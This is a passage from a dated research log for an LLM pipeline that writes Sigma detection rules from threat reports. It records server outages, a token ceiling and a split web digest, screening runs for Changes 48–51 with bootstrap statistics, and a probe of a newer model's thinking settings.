order and resume skips the saved ones), one shell loop in one tab that stops if a run gives up. Interleaving keeps the
two arms on the same cases in the same hours, which is what "same night, together" was for, and if the Spark halts
again the saved pairs stay balanced. **Disclosed:** rows from here were made with the arms not sharing the server;
per-case times (`elapsed_s`) of this part are not comparable with the earlier part (time is not a measure of this
run). The Spark halted, so it was restarted: the rows after the resume are a further segment (before the 10-07 11:18
restart, between, after), reported apart as well as together. If the lab caps the context, the preflight's `ollama ps`
records it; the largest call so far (94,661 prompt + 16,384 output tokens = 111,045) fits in 131,072, and after the
run every call's `prompt_tokens` is checked against the cap (a prompt longer than the context would be cut silently).

**The Change 48 run** (planned 2026-10-07, not started) runs the same way: its two arms interleaved one case at a time,
not in parallel.

## 2026-10-08 — The Spark is back at a new address; the Change 45 run resumes (one case at a time)

**The Spark (server state, recorded per P-B):** it came back at a **new IP address** (user), and a new host name.
Same machine: its SSH host key (ed25519) has the same fingerprint as the old
address's, checked before trusting it; the new address was added to `known_hosts` and `.env`'s
`SPARK_SSH_HOST` changed (the only place the code reads it). **Restarted 2026-10-08 09:19:51** (its clock); Ollama
**0.34.1**, `qwen3-coder:30b` id **`06c1097efce0`** — both unchanged; context still **262,144** (the lab's ~128K cap is
not in place yet). Preflight in `../SigmaAssistant-c45` (frozen code) **passed at ~10:50**: tunnel, model, context,
828 tests, 2-case smoke CITABLE (`eval/results/c45_resume2.preflight.log`, local).
**Resumed** with the interleaved loop fixed in the entry before this one (one tab; B to case 43, then A and B one case
at a time to 60). The rows from here are the third segment (after the 10-08 restart).

## 2026-10-08 — Change 45 run: the order changed to all of B, then all of A (user's choice)

The interleaving fixed above costs ~1–2 min of start-up on the laptop per switch (~50 min over the 34 switches); the
user chose **all of B (to case 60), then all of A (44–60)** over blocks of 6 or one case at a time, knowing the cost:
if the Spark changes (the lab's context cap, a restart) or halts partway, mostly A's last cases are affected, and
fewer pairs are complete until both arms finish. Still one request at a time. The loop is stopped right after a B row
is written (no case lost) and replaced by the original two commands run one after the other (no `--limit`). Any
server change during the rest of the run is recorded with the time and the rows it falls between.

## 2026-10-08 — Change 45 run: fourth stop (the Spark halted again ~11:27, one request at a time) — all three halts during a large web-digest call

**What happened:** with only arm B running (one request at a time), the last row was written 11:25:52 (B 45/60; A 43/60;
0 errors); the next case (`bd3b3fff…`, the Commvault report) failed from its web-digest call on, and the tunnel could
not be rebuilt. 11:57: the Spark answers neither SSH nor ping; USF DNS answers (the VPN is up).

**Pattern (operational, read from the run's own log `c45B_tuning60.log` and rows, ad-hoc query; not a thesis measure):**
the call in flight at each of the three halts was a **web-digest call**: 10-06 (case `76bc1601`, 3CX), 10-07 20:00
(`e710a880`, AMOS), 10-08 11:27 (`bd3b3fff`, Commvault). The 10-07 16:05 outage, when the Spark did *not* halt (a
network-path fault), happened during a review call. The two halted digests that were later redone went through
(prompts 28,099 and 31,324 tokens — ranks 39 and 42 of the 45 digests done; the other stages' calls in this run max out
at 27,457, median 8,811); the Commvault digest reads two ~70,000-character pages (its size is an estimate until it
runs). So: every halt came during a long-prompt call; the same call succeeds when repeated (not one bad input); and one
request at a time did not prevent it. Consistent with the lab's power/firmware reading (reading a long prompt is the
heaviest sustained GPU load). Rows kept; nothing resumed — the Spark is down, and the next step is the user's and the
lab's (run as is, or shorten the digest's input; the latter would be a change to Change 45).

## 2026-10-08 — Change 49: smaller requests to the Spark (the web digest in pieces; a ceiling on every request) — design, fixed before the code

**Why:** all three Spark halts came during a web-digest call with a long prompt (entry above); the user: "it is
definitively our issue, we are breaking the spark and we need to stop that." User's choices: **split the web summary +
a ceiling** (over the strict option, ~16k on every step, which would change every stage and void the comparisons), and
**exact token counts** (download approved: Qwen's `tokenizer.json`, 7,032,399 bytes, from
`huggingface.co/Qwen/Qwen3-Coder-30B-A3B-Instruct` at commit `b2cff64`; its git blob hash matches the server's etag
`90c73275…`; kept in `data/tokenizer/`, gitignored; read by the `tokenizers` library already installed).

**1. Counting (`backend/token_count.py`):** `count_tokens(text)` with that tokenizer. If the file is missing, a
conservative estimate — characters ÷ 2 (every call recorded so far has ≥ 2.0 characters per token; web pages run at
~2.3, prose ~3.9) — and a printed warning, so a missing file makes the limits stricter, never looser.

**2. The ceiling (`OllamaLLMClient.generate`):** before anything is sent, the request (system message + prompt + a
64-token allowance for the chat template) is counted; **over 30,000 tokens it is not sent** — a `PromptTooLarge` error,
recorded in the telemetry as a refused call (`refused: true`), never retried. 30,000 sits above every call the other
stages have made (largest 29,347, generation, `c45A`), so it changes nothing that has run so far; it stops anything
bigger. A refusal is a finding about the pipeline, not an outage: the harness's stop rule (`unmeasured_reason`) does
not count refused calls, the stage fails as on any failed call, and the case's row records it.

**3. The web digest in pieces (`WebEnrichStage`):** every kept page is still read in full, the model still decides
what matters, and code still checks every string against its whole page:
- each piece's prompt is ≤ **16,000 tokens** (well below the halted 28,099 and 31,324; near the other stages' median
  of ~9–11k): the report's opening — its first **6,000 tokens** (the whole report took up to ~25k on its own; the
  opening says which attack it is) — plus as many pages as fit;
- the pages keep one numbering across pieces (`[1]`…`[n]`), so an item's citation means the same page in any piece;
  a page too long for one piece is split at line breaks into parts (`[n] … (part k of m)`), a line too long at a token
  boundary;
- each piece is one call; a cut answer keeps its complete items, a failed piece is recorded and the others go on;
- the items of all pieces are checked together against the whole pages (`check_digest`, unchanged); then, since the
  model now sees only the report's opening, **code drops a string the full report already contains** (reason "already
  in the report": the digest is for what the report does not say) and an item whose strings were all dropped; an item
  whose strings all appear in an item already kept from the same page is dropped as a duplicate;
- recorded: per piece the page numbers, its token count, error, cut and items proposed; the report tokens shown; the
  totals as before (`proposed`, `kept`, `dropped`, `error`, `cut`), so `web_effect.py` reads it unchanged.

**Tests first, seen to fail; offline** (a stand-in counter and client; the tokenizer test skips if the file is
absent). **Then, before any run:** a live check on the Spark with small prompts only — our count against Ollama's
`prompt_tokens` — and the run plan in its own entry. The Change 45 run's B arm is redone from its start with Change 49
(its 45 rows used the one-call digest); A does not use the web stage.

## 2026-10-08 — Change 49 built (tests first): the web digest in pieces, a ceiling on every request, exact counts

**Built as designed** (entry above): `backend/token_count.py` (Qwen's tokenizer; characters ÷ 2 without the file);
`OllamaLLMClient.generate` refuses a request over **30,000 tokens** (system message + prompt + 64) before sending it
(`PromptTooLarge`, telemetry `refused: true`); a stage does not retry a refusal (`base_stage.llm_call`); the harness's
stop rule (`unmeasured_reason`) does not count one; the web digest runs in pieces of ≤ **16,000 tokens** with the
report's first **6,000**, one numbering across pieces, long pages in parts, and `drop_known` after `check_digest`.
**Tests:** 20 new (`test_token_count.py` 4, `test_prompt_ceiling.py` 6, `test_web_digest_pieces.py` 10), each file
seen failing first (no code); two were wrong in the test itself and fixed there (a substring count that also matched
the file path; the abstract stage class instantiated directly). One real hazard found by a test: without the explicit
rule, a stage *retried* a refusal, because its token count ("34291") contains "429", which the retry rule reads as a
rate limit (the test took 35 s of back-off). **Suite: 889 passed** (869 + 20).
**Offline size check** (`eval/digest_piece_sizes.py`, committed; no request sent; the worst case — the corpus's
longest text as the report, no page dropped as the case's own): over the 55 saved searches of
`eval/web_snapshots/tuning60.jsonl`, **133 digest requests (2.4 per search, at most 11); largest 15,987 tokens, median
13,911; none over 16,000** — against one request per search before, up to 94,661 tokens.
**Still to do before any run:** the live check on the Spark (small prompts only: our count against Ollama's
`prompt_tokens`), then the run plan.

## 2026-10-10 — Lab machine details removed from this log (user's request)

The repository is public; at the user's request the Spark's network addresses, host names, the SSH user name, the VPN
address and the host-key fingerprint were removed from eight lines of earlier entries (2026-09-13, 2026-10-07,
2026-10-08), replaced by neutral words ("a new IP address", `<user>@<spark-address>`). Only those details changed; no
result, plan or decision in those entries was touched. They remain in the earlier commits of the repository's history.

## 2026-10-12 — Changes 50 and 51: the attack-vector step's log-source guess (two alternatives) — design, fixed before the code

**Why (post-hoc, latest full run `c42B_tuning60`; the counting tool is committed with this work before any run):**
the attack-vector step names where the attack would be seen (`primary_telemetry`) from 13 labels of the pipeline's own
(added 2026-05-14 in `f457855`, "where the initial exploit would be visible"; 7 map to a Sigma category). The
analysis step's top log-source pick has the same category as that guess in **44 of the 50** cases where the guess is a
Sigma category; the guess alone matches the human rule's category in 24 of 60, the analysis's top pick in 25 — the
analysis mostly repeats it. Almost every wrong first rule is the analysis's pick (`diagnose_logsource.py`:
followed_wrong 21, ranked_low 10 of 33; the rule writer follows the top pick in 53 of 58). The guess reaches three
log-source decisions: the analysis prompt (the summary line "Primary telemetry: …", under "anchor everything to this"),
the rule writer's prompt (the same summary) and the rule writer's field-taxonomy lookup query (`stage_generate.py`).
**User (2026-10-12):** test both parked options, "not the current again" (what the two are compared against is
decided in the run plan).

**Change 50 — the guess stops steering** (branch `c50-guess-not-shown`, off `main`):
- `AttackVectorStage.format_vector_summary(attack_vector, telemetry=True)`; the analysis prompt and the rule writer's
  prompt get the summary **without** the "Primary telemetry" line; the rule writer's taxonomy query drops the guess.
- Unchanged on purpose: the attack-vector prompt and answer (the guess is still made and recorded, and shown to the
  analyst in the web app as "Seen in"), the analysis's ATT&CK search query (built with the line, byte-identical to
  today — it is not a log-source decision), every other line of the summary, the "anchor" heading.
- The analysis step, which has SigmaHQ's full menu, becomes the only place the log source is chosen.

**Change 51 — the first step picks from SigmaHQ's menu** (branch `c51-sigma-menu`, off `main`):
- `ATTACK_VECTOR_EXTRACTION` §4: `primary_telemetry` and `secondary_telemetry` are written as SigmaHQ log sources
  from the same two tables the analysis gets (`format_category_table`, `format_service_table`) — a category name, or
  `product/service` for the second table — instead of the 13 labels. The sentence's guidance is kept, its example
  names translated (`webserver_access_log` → `webserver`; host: `process_creation`, `file_event`, `registry_event`).
- The three worked examples change only in these two fields: A `process_creation`, [`registry_event`, `file_event`]
  (`email_gateway` has no SigmaHQ log source); B `webserver`, [`process_creation`, `zeek/http`] (for `network_ids`);
  C `process_creation`, [`file_event`, `linux/auditd`] (for `auth_log`).
- `describe_telemetry` shows a menu value in Sigma's terms (a category; or product and service); a value not on the
  menu is shown as such. Code records whether the guess is on the menu (`primary_telemetry_on_table`); it does not
  enforce it (the model decides, code checks and records).
- Everything downstream unchanged: the guess still reaches the analysis and the rule writer as today, now in Sigma's
  vocabulary.

**Measures, added to `eval/diagnose_logsource.py` first (tests first, on `main`):** *follows the guess* — the
analysis's top pick has the guess's category (or, for a `product/service` guess, its product and service); the web
counts also read Sigma's web names (`webserver`, `proxy`), which Change 51's guesses use. Both are post-hoc
(defined after looking at `c42B`, named here before any run of 50 or 51).

**Then:** each change on its own branch, tests first, full suite; nothing merged into `main` before a run. The run
plan (arms, comparison point, gate) in its own entry before any run; **no run until the lab clears the Spark** (the
user's word).

**Measure committed (Changes 50/51, `eval/diagnose_logsource.py`; tests first, 4 new, seen to fail):**
`guess_in_sigma_terms`, `top_follows_guess` ("analysis top pick follows the attack-vector guess") and Sigma's web names
in `WEB_TELEMETRY` (old runs' counts unchanged: their labels are never `webserver`/`proxy`). On `c42B_tuning60`, over
the 58 rows S3 scores (the tool's population for every measure): **the top pick follows the guess in 42 of the 47**
cases whose guess has Sigma terms. (The design entry's 44 of 50 was an ad-hoc count over all 60 rows; this is the
committed figure to cite.) Suite: 893 pass.

**Built (each on its own branch off `70b010e`; nothing merged into `main`):**
- **Change 50** — branch `c50-guess-not-shown`, `a8e7231`: `format_vector_summary(..., telemetry=False)` for the analysis
  and rule-writer prompts; the taxonomy query drops the guess. Tests first (`test_change50_guess_not_shown.py`, 6:
  4 seen to fail, 2 hold what must not change — the ATT&CK search query byte-identical, the guess still asked for).
  No existing test changed; 899 pass.
- **Change 51** — branch `c51-sigma-menu`, `abd2871`: §4 of `ATTACK_VECTOR_EXTRACTION` asks for a SigmaHQ log source
  from the two tables (a category, or `product/service`, `/service` when the product is "(none)"), the examples'
  six telemetry values translated as designed, `describe_telemetry` reads menu values, `primary_telemetry_on_table`
  recorded. Tests first (`test_change51_sigma_menu.py`, 6, seen to fail; one pins `main`'s prompt outside §4 and the
  telemetry fields by SHA-256). Two existing tests pinned the old vocabulary and were updated to the new one
  (`test_attack_vector_prompt.py`: the web example is `webserver`; `test_telemetry_vocabulary.py`: the prompt lists
  no labels of its own, the 13 old ones stay described for old rows); 899 pass. The step's instructions grow from
  ~1,200 to ~2,900 tokens plus the tables (~1,700), well under the 30,000 ceiling.
**Next:** the run plan (arms, comparison point, gate) in its own entry; no run until the lab clears the Spark.
**Correction (same day):** the sizes above were not measured. Measured (`backend.token_count`): `main`'s
attack-vector instructions are **2,849 tokens**; Change 51's are 2,871 plus the two tables (1,681), **~4,550** — still
well under the 30,000 ceiling.

## 2026-10-13 — The lab cleared the Spark; its state recorded (no request sent)

User: the lab gave the clear to use the Spark again ("Don't start nothing yet"). Checked without any model request:
the VPN works; the Spark answers at the same address with the same host key; tunnel rebuilt (HTTP 200). **Server
state (P-B):** restarted **2026-10-13 15:51**; Ollama **0.34.1**; `qwen3-coder:30b` id **`06c1097efce0`** (both
unchanged); **the lab changed Ollama's settings**: `OLLAMA_CONTEXT_LENGTH=131072` (was 262,144 — the cap they
proposed), `OLLAMA_NUM_PARALLEL=2`, `OLLAMA_MAX_LOADED_MODELS=1` (only one model in memory: another user's model
would unload ours). At 19:34: no model loaded, no connection to Ollama, the GPU idle.
**For the runs:** our largest possible request (30,000 in + 16,384 out ≈ 46,400 tokens, Change 49) fits 131,072;
the preflight's context check (≥ 32,768) passes on this value. Runs from now on are a new server-state segment
(another context size; restarts since the last runs) — one more reason the comparison point for Changes 50/51 is a
same-day run, not an old one. Still one request at a time. Not done yet, waiting for the user: the preflight (its
smoke run sends requests) and Change 49's live check with small prompts.
**Preflight passed (user: "Lets run the pre-run check"; one request at a time; nothing else running) on `main`
`a7b64ae`:** tunnel; model (a 13-token request); context **131,072** (≥ 32,768); 893 tests; 2-case smoke CITABLE —
7 requests per case, the largest prompt 12,382 tokens, none refused or failed, 140–147 s per case. The Spark answered
throughout and after (HTTP 200). No run started.

## 2026-10-13 — Change 49's live check: the laptop counts requests exactly as the Spark does (+8/+13 template tokens)

User: "run the small-prompt check". **Code:** `llm_client.request_messages` / `request_token_count` (the ceiling's own
count, now shared; `generate` uses them — behaviour unchanged; a test first, seen to fail); `eval/check_token_count.py`
sends 5 small requests through the pipeline's client, **one at a time**, each asking for a 6-token answer, and
compares our count (without the 64-token allowance) with Ollama's `prompt_tokens`; its verdict function has 3 offline
tests (written with the script, not seen failing first). Suite: 897 pass. Nothing else was sending.
**Result (36 s; the Spark answered throughout and after):**

| Request | Ours | Ollama | Ollama − ours |
|---|---|---|---|
| short sentence | 48 | 61 | 13 |
| report slice (6,000 chars) | 1,621 | 1,634 | 13 |
| dense web page slice (6,000 chars) | 1,865 | 1,878 | 13 |
| report slice, no system message | 1,598 | 1,606 | 8 |
| dense page, no system message | 1,842 | 1,850 | 8 |

**PASS:** the counts agree exactly apart from the chat template's fixed tokens — **13 with the JSON system message,
8 without** — well inside the 64-token allowance. So the ceiling and the digest pieces mean what they say: a request
the laptop counts at ≤ 30,000 is ≤ 30,000 − 51 on the Spark.

## 2026-10-13 — Change 48 run: what changed since its plan (2026-10-07), fixed before it starts

User: run order 48 → 50/51 → 45 (my recommendation: 50/51 are built on today's `main`, which includes Change 48; this
is an ordinary run with no web requests, first after the lab's clearance); "all A then all B, start when checks pass".
**Changes to the plan of 2026-10-07 (its arms, cases, gate and measures stand):**
1. **Change 49's ceiling and counting added to both arms**, identically (the code and tests of `871804d`, applied to
   each worktree; A `6895c64` on `c48-before`, B `f6ec6eb` on the new branch `c48-after`): the arms were frozen before
   Change 49, so nothing guaranteed the 30,000-token limit told to the lab. Without web search the change is inert
   unless a request would exceed 30,000 tokens (never seen: largest 29,347); a refusal would be recorded. Checked: the
   arms' `backend/` still differs by exactly Change 48's patch (identical to `95eb07d`'s lines); each arm uses the
   tokenizer file (linked into `data/tokenizer`); tests from each arm's folder — **A 885, B 889** (865/869 + 20).
2. **One request at a time:** all of A, then all of B (B starts only if A ends cleanly), not the two together.
3. **Server state:** the Spark restarted 2026-10-13 15:51; context now 131,072, `NUM_PARALLEL=2`,
   `MAX_LOADED_MODELS=1` (entry above) — the same for both arms.
**Preflights passed** (one after the other): A and B — tunnel, model, context 131,072, tests, 2-case smoke CITABLE.

## 2026-10-15 — Change 48 run: interrupted by the user's home network (10-13 ~22:10); resumed

The user's home Wi-Fi went down on 2026-10-13; arm A stopped at case 20/60 (`24c4d154…`, its row not written; a review
call got "Connection error") after **19 rows, 0 errors**; `run_resilient` gave up; arm B had not started (by design).
2026-10-15 11:30: VPN up, the Spark reachable with the same host key, tunnel rebuilt (HTTP 200). **Server state
unchanged since the run started** (restarted 10-13 15:51; Ollama 0.34.1; model `06c1097efce0`; context 131,072,
`NUM_PARALLEL=2`, `MAX_LOADED_MODELS=1`), so no new segment. Seen: the model loaded and used minutes earlier by
another user (we had sent nothing since 10-13); we keep sending one request at a time. Resumed with the same command
(A from case 20, then all of B).
**2026-10-15 — second interruption (not the network):** arm A finished at 13:15 (**60/60, 0 errors, 0 refused**);
arm B started on its own and saved 34 rows (0 errors) by 14:53. At ~14:56 B's process was stopped from outside,
mid-case 35 (after its generation, before review): the run log ends with no error and no reconnection attempt, and
the terminal tab came back as a fresh shell — the desktop app's session restarted and closed the terminal panel's
tabs with it. The Spark was untouched (no restart, same settings). Case 35 was not written; B resumed from it with the
same command (~15:10).

## 2026-10-15 — Change 48 run: result — the gate passes (mechanism and no harm); a lower detection score to watch

**Runs:** `c48A_tuning60` (A, `6895c64`) and `c48B_tuning60` (B, `f6ec6eb`): 60/60 each, 0 errors, 0 refused, both
**CITABLE** (`summarise.py`); one request at a time, A then B, one server state (two interruptions, logged above).
**Gate 1 — mechanism** (`signature_grounding.py`): payload signatures **not in the report that a rule uses: A 24 → B
10** — fewer in B: **passes**.
**Gate 2 — no harm** (`compare_arms.py`, paired, bootstrap 10,000, seed 0; B − A): S3u −0.017 [−0.067, +0.033]; S5u
−0.044 [−0.093, +0.004]; S5vu +0.010 [−0.029, +0.045]; S1 +0.033 [−0.033, +0.100]; S4 −0.035 [−0.130, +0.059] — **no
CI entirely below 0: passes.** **Per the plan, Change 48 is kept** (it is already in `main`).
**Reported, not gating:**
- Signatures (A → B): 232 → 213; not in the report 38 (16%) → 24 (11%); in the report 165 → 169; in parts 29 → 20;
  **`inferred_from_class` 0 → 0** (the expectation "more marked inferred" did not happen: the model drops unsupported
  patterns rather than labelling them). Used by a rule: in the report 127/165 (77%) → 97/169 (57%); in parts 12 → 5;
  not in the report 24/38 (63%) → 10/24 (42%) — **the rule writer uses fewer candidates of every kind**, not only the
  unsupported ones.
- **S5 (field names, rules that parse) 0.334 → 0.282, −0.052 [−0.101, −0.005] — the only CI entirely below 0**, with
  S5u, its gating twin, at −0.044 [−0.093, +0.004]. Plausibly the same thing as the line above: fewer patterns used,
  fewer of the human rule's fields. Context: two runs of identical code have moved S5 by +0.086 (CH7 50), so a
  single-run change of this size is within run-to-run noise; it is a signal to watch, not a measured effect.
- P 0.417 → 0.367 (−0.050 [−0.117, +0.017]); Pany 0.517 → 0.517; S4p, Tgold, Tgoldp lower, all CIs across 0; rules
  per case 4.18 → 4.00; rows with a second generation 36 → 45; seconds 186 → 169; tokens +4,389 [−238, +8,969].
**Next:** Changes 50/51 (built on `main`, which has Change 48) — their runs will show S5 with Change 48 again.

## 2026-10-15 — Changes 50/51: the run plan (stage 1, screening on the tuning set) — fixed before the run

User: order 48 → 50/51 → 45; "prepare the Change 50/51 run … one at a time"; the plan as drafted and shown 2026-10-13
(thresholds below), with one improvement found while preparing it:
**Reference — no extra run:** `c48B_tuning60` (Change 48's "with" arm, run 2026-10-15) has **exactly** the arms'
base pipeline — `backend/` and `run_eval.py` of `c48-after` and of `70b010e` are identical (`git diff`: empty) —
under the same server state (restart 10-13 15:51, context 131,072, `NUM_PARALLEL=2`, `MAX_LOADED_MODELS=1`). So each
option is compared case by case with today's pipeline without running it again (the user: "not the current again");
disclosed: a different day, one run each. Reference figures (`diagnose_logsource.py`, `compare_arms.py --manifest`):
P 22/60, S3u 22/60; the analysis follows the guess 44 of 49; the guess names the gold's log source 19 of 59; on the
menu 50 of 59.
**Arms** (frozen worktrees off `70b010e`, with data links incl. `data/tokenizer`; the 60 tuning cases, `--sample 60
--seed 0 --no-web-enrich`, `run_resilient`, one run each):
- **C50** — `c50-guess-not-shown` `a8e7231` → `../SigmaAssistant-c50`, `c50_tuning60.jsonl`;
- **C51** — `c51-sigma-menu` `abd2871` → `../SigmaAssistant-c51`, `c51_tuning60.jsonl`.
**One request at a time:** all of C50, then all of C51 (C51 starts only if C50 ends cleanly); started under `nohup`,
so a restart of the desktop app cannot stop it (2026-10-15 lesson).
**Mechanism, fixed now:** C50 — the analysis follows the (still recorded) guess in **≤ 80%** of the cases with Sigma
terms (reference 44/49 = 90%; earlier runs 88–92%). C51 — the guess is on SigmaHQ's menu in **≥ 90%** of scored cases,
and names a log source none of the old labels could (outside their 7 categories) in **≥ 5** cases.
**Screening rule for stage 2, fixed now:** an option goes on only if (1) its mechanism holds, (2) **P ≥ 29 of 60** (3
above the best earlier run of today's log-source logic: those span 22–26, by noise alone), and (3) **S3u ≥ 21 of 60**
(not below the worst earlier run). Both pass → the higher P (tie: S3u). Neither → a negative result, written up like
Change 38; nothing merged.
**Reported, not gating:** paired with CIs (`compare_arms.py --manifest`): C50 − reference, C51 − reference, C51 − C50
on P, Pany, S3u, S5u, S5vu, S1, S4 and the rest; `diagnose_logsource.py` buckets, follows-guess, guess right, guess on
the menu; rules per case, seconds, tokens.
**Stage 2 (only for an option that passes):** confirmation set 2 (`eval/manifest_confirm2.jsonl`, 60 fresh, unused),
today's pipeline vs the option, same day, one request at a time — its runs per arm and gate in its own entry first.
**When:** after the preflights, on the user's go.
**Preflights (one after the other):** C50 **passed** (tunnel, model, context 131,072, 899 tests, smoke CITABLE). C51
**failed at the context step**: `qwen3-coder:30b` was not in `ollama ps` — at 22:02 the Spark had another user's model
loaded (`qwen3.6:latest`, 26 GB, used minutes earlier); with `MAX_LOADED_MODELS=1` it had evicted ours. Not a code
fault (C51's tests passed; C50's identical check passed minutes before). **Not started:** running now would make the
Spark swap the two models back and forth (an 18 GB load per swap), slowing both users and loading the machine — the
opposite of the lab's request. C51's preflight is repeated, and the run started, when the Spark is free.
**Started 2026-10-15 ~23:40 (user: "start the run now"):** at 23:31 the Spark was idle (no model loaded, GPU 0%, no
connection of ours). Tunnel rebuilt (it had dropped while idle); **C51's preflight repeated and passed** (tunnel,
model, context 131,072, 899 tests, smoke CITABLE); C50's had passed at ~21:52 (same code, same server state). Run
started detached (`nohup`, own session), all of C50 then all of C51, one request at a time.

## 2026-10-16 — Changes 50/51 screening: both mechanisms work; neither option reaches the screening bar → not merged

**Runs:** `c50_tuning60` (C50, `a8e7231`) and `c51_tuning60` (C51, `abd2871`), 60/60 each, 0 errors, 0 refused, both
**CITABLE**; one request at a time, C50 then C51, detached, no interruption (2026-10-15 23:40 → 2026-10-16 06:03);
same server state as the reference `c48B_tuning60` (identical base pipeline, run 2026-10-15).
**Mechanism (plan thresholds) — both hold** (`diagnose_logsource.py`):
- C50: the analysis follows the (still recorded) guess in **31 of 48** (65%; ≤ 80% required; reference 44/49 = 90%).
- C51: the guess is on SigmaHQ's menu in **59 of 60** (≥ 90%); it names a log source the old labels could not in
  **8** (≥ 5) — counted by `guess_beyond_old_labels`, defined in the plan before the run, **its code written after the
  run** (tests first, seen to fail). The guess itself names the gold's log source in 24 of 60 (reference 19/59), and
  the analysis follows it in 47 of 58 (81%).
**Screening rule — neither passes:** P (top pick = gold) **C50 26 / 60, C51 24 / 60**, against the required **≥ 29**
(S3u C50 26, C51 25 — both ≥ 21). **Per the plan: a negative result; nothing merged; stage 2 not run** (confirmation
set 2 stays unused). The branches stay as the record.
**Reported, not gating (paired, `compare_arms.py --manifest`, bootstrap 10,000, seed 0; one run each):**

| B − A | P | S3u | S5u | S5 | S5vu | S4 | S1 | rules |
|---|---|---|---|---|---|---|---|---|
| C50 − ref | +0.067 [−0.017, +0.167] | +0.067 [−0.017, +0.167] | +0.078 [+0.004, +0.154] | +0.081 [+0.005, +0.160] | −0.007 | −0.049 | 0.000 | −0.15 |
| C51 − ref | +0.033 [−0.050, +0.117] | +0.050 [+0.000, +0.117] | +0.076 [+0.021, +0.138] | +0.077 [+0.022, +0.140] | +0.003 | −0.027 | +0.017 | +0.38 [+0.05, +0.80] |
| C51 − C50 | −0.033 | −0.017 | −0.002 | −0.002 | +0.010 | +0.021 | +0.017 | +0.53 [+0.15, +1.00] |

**Reading, with the caveat that matters:** both options moved P and S3u up against the reference (+2 to +4 reports),
inside the range earlier runs of today's log-source logic reach by noise (P 22–26, S3u 21–26). Their S5u/S5 gains have
CIs above 0, but **the reference is a low S5 run**: S5u of the four runs on these reports — `c48A` 0.317, `c48B` (the
reference) 0.273, C50 0.351, C51 0.349 — and two identical runs have differed by 0.086 (CH7 50); so the S5 gains are
not claimed. What is shown: removing the guess from the later prompts cuts the analysis's copying of it from 90% to
65% without measurable harm (C50); a guess from SigmaHQ's menu is right more often than the old label (24 vs 19 of
60) and is still copied (81%) (C51) — the anchor moves, it does not go away. Neither shifts the picks beyond noise.

## 2026-10-16 — Change 51 merged into `main` (user's decision, on design grounds)

User, after the screening above ("I think that the list/table of the log source from sigmaHQ is definitively better
than the previous list that we had"): **merge Change 51**; Change 50 stays on its branch as the record. This is a
decision after the result, not a pass of the screening (as with Change 42): Change 51 is kept **for its design** — one
vocabulary from the first stage to the rule, the guess a real SigmaHQ log source (59 of 60 vs ~50 of 59 with the old
labels, 6 of which have no Sigma meaning), able to name sources the old labels could not (8) — with **no measured
harm** (no guard lower with a CI below 0; S1 60/60). **Not claimed:** that it improves the final log-source pick (P 24
of 60 vs the reference's 22, inside run-to-run noise). Merge `1c92676` (no file touched by both sides since
`70b010e`); **906 tests pass**. CH4 notes updated (the attack-vector row: candidates 0–8, Change 48; the guess from the
menu, Change 51); CH6 6.5h updated. Every run from here includes Change 51.

## 2026-10-16 — A newer model (qwen3.6:latest): the probe's plan, part 1 — fixed before any request

**User:** "I want to change the model to the qwen3.6 that is already on the spark" — decided as an experiment, **before
the web run** (the web run measures whether web search helps the model we keep); "I would use the :latest too" (the
other lab user runs `:latest`, so the two of us stop evicting each other's model under `MAX_LOADED_MODELS=1`).
`qwen3.6:latest` on the Spark: `qwen35moe`, 36.0B, Q4_K_M, capabilities completion/vision/tools/**thinking**,
Modelfile defaults **temperature 1, presence_penalty 1.5**, top_k 20, top_p 0.95 (`ollama show`). Ours today:
`qwen3-coder:30b` (no thinking; repeat_penalty 1.05).
**Open questions the probe answers before any pipeline run:** (1) does the model "think" through our
OpenAI-compatible endpoint by default, how does the answer show it, and which request field turns it off (thinking
makes requests much longer — the lab's concern — and counts against the 16,384-token answer limit)? (2) does a
`presence_penalty` sent with the request override the Modelfile's 1.5 (a penalty on repeated words could distort our
JSON, which repeats its keys)?
**Part 1 — settings** (`eval/probe_model_settings.py`; raw HTTP to `/v1/chat/completions`, the endpoint the pipeline
uses; **one request at a time**; temperature 0; `max_tokens` 4,096; the pipeline's JSON system message):
- T1–T3, a tiny prompt (`{"ok": true}`): **T1** nothing extra; **T2** `"think": false`; **T3** `"reasoning_effort":
  "none"`. Recorded: the answer, any reasoning (a `reasoning` field or `<think>` text), completion tokens, seconds.
- J1–J3, a prompt whose JSON repeats its keys (15 objects with the same two keys), with the thinking setting found to
  be off (else T1's): **J1, J2** no penalty sent (twice: are identical requests identical?), **J3**
  `presence_penalty: 0`. If J1 = J2 and J3 differs, the request's value overrides the Modelfile's.
- 6 requests, all small; the Spark checked free of other work first. Nothing in the pipeline changes.
**Then:** part 2 — the pipeline on 2 reports (the preflight's sample) with `qwen3.6:latest` and the settings part 1
finds, against qwen3-coder on the same 2 reports (tokens, thinking, cut answers, unreadable answers, seconds, valid
rules) — after a small code change to send those settings (tests first), in its own log entry. Then one tuning-set run
against `c51_tuning60` (today's `main` on qwen3-coder, same server state), its plan fixed first.

## 2026-10-16 — qwen3.6:latest probe, part 1: thinking is on by default; `reasoning_effort: "none"` turns it off; the JSON is unharmed

`eval/probe_model_settings.py` (plan above; 6 requests, one at a time; 07:5x, the Spark idle — no model loaded, GPU
0% — tunnel rebuilt). Output `eval/results/probe_qwen36_settings.jsonl`.
- **Thinking is on by default** through the OpenAI-compatible endpoint: T1 (a 6-token answer) used **166 completion
  tokens**; the reasoning comes back in a separate `reasoning` field (560 characters, "Thinking Process: 1. Analyze
  User Input…"), the `content` stays the clean answer, and **`completion_tokens` counts the thinking** (so it counts
  against the 16,384-token answer limit).
- **`"think": false` does not turn it off** on this endpoint (T2: 166 tokens, the same reasoning). **`"reasoning_effort":
  "none"` does** (T3: 6 tokens, no reasoning, 0.4 s).
- **Presence penalty: no effect seen** — J1, J2 (no penalty sent) and J3 (`presence_penalty: 0`) gave identical answers,
  each **valid JSON with all 15 repeated objects exactly as asked**. Identical requests were identical (J1 = J2). So
  whether the request's value overrides the Modelfile's 1.5 is not shown, but the case it was a worry for — JSON that
  repeats its keys — comes out intact with the Modelfile's defaults.
**For part 2:** send `reasoning_effort: "none"` with every request to `qwen3.6:latest` (thinking off: requests as
short as today's, the same answer limit); no penalty setting needed.

## 2026-10-16 — qwen3.6 probe, part 2: thinking per step — plan, fixed before the code and any request

**User:** "why do we have reasoning_effort in none? there are some parts that I would really like the model to
reason" → thinking **on for the attack vector, the analysis and rule writing**; off for the PoC analysis, the web
digest and the review (the user's choice of steps).
**Code (tests first):** an optional setting `OLLAMA_THINK_STAGES` (comma-separated stage names). **Unset: nothing is
sent — qwen3-coder runs are byte-identical to today.** Set: a request from a listed stage is sent as is (the model
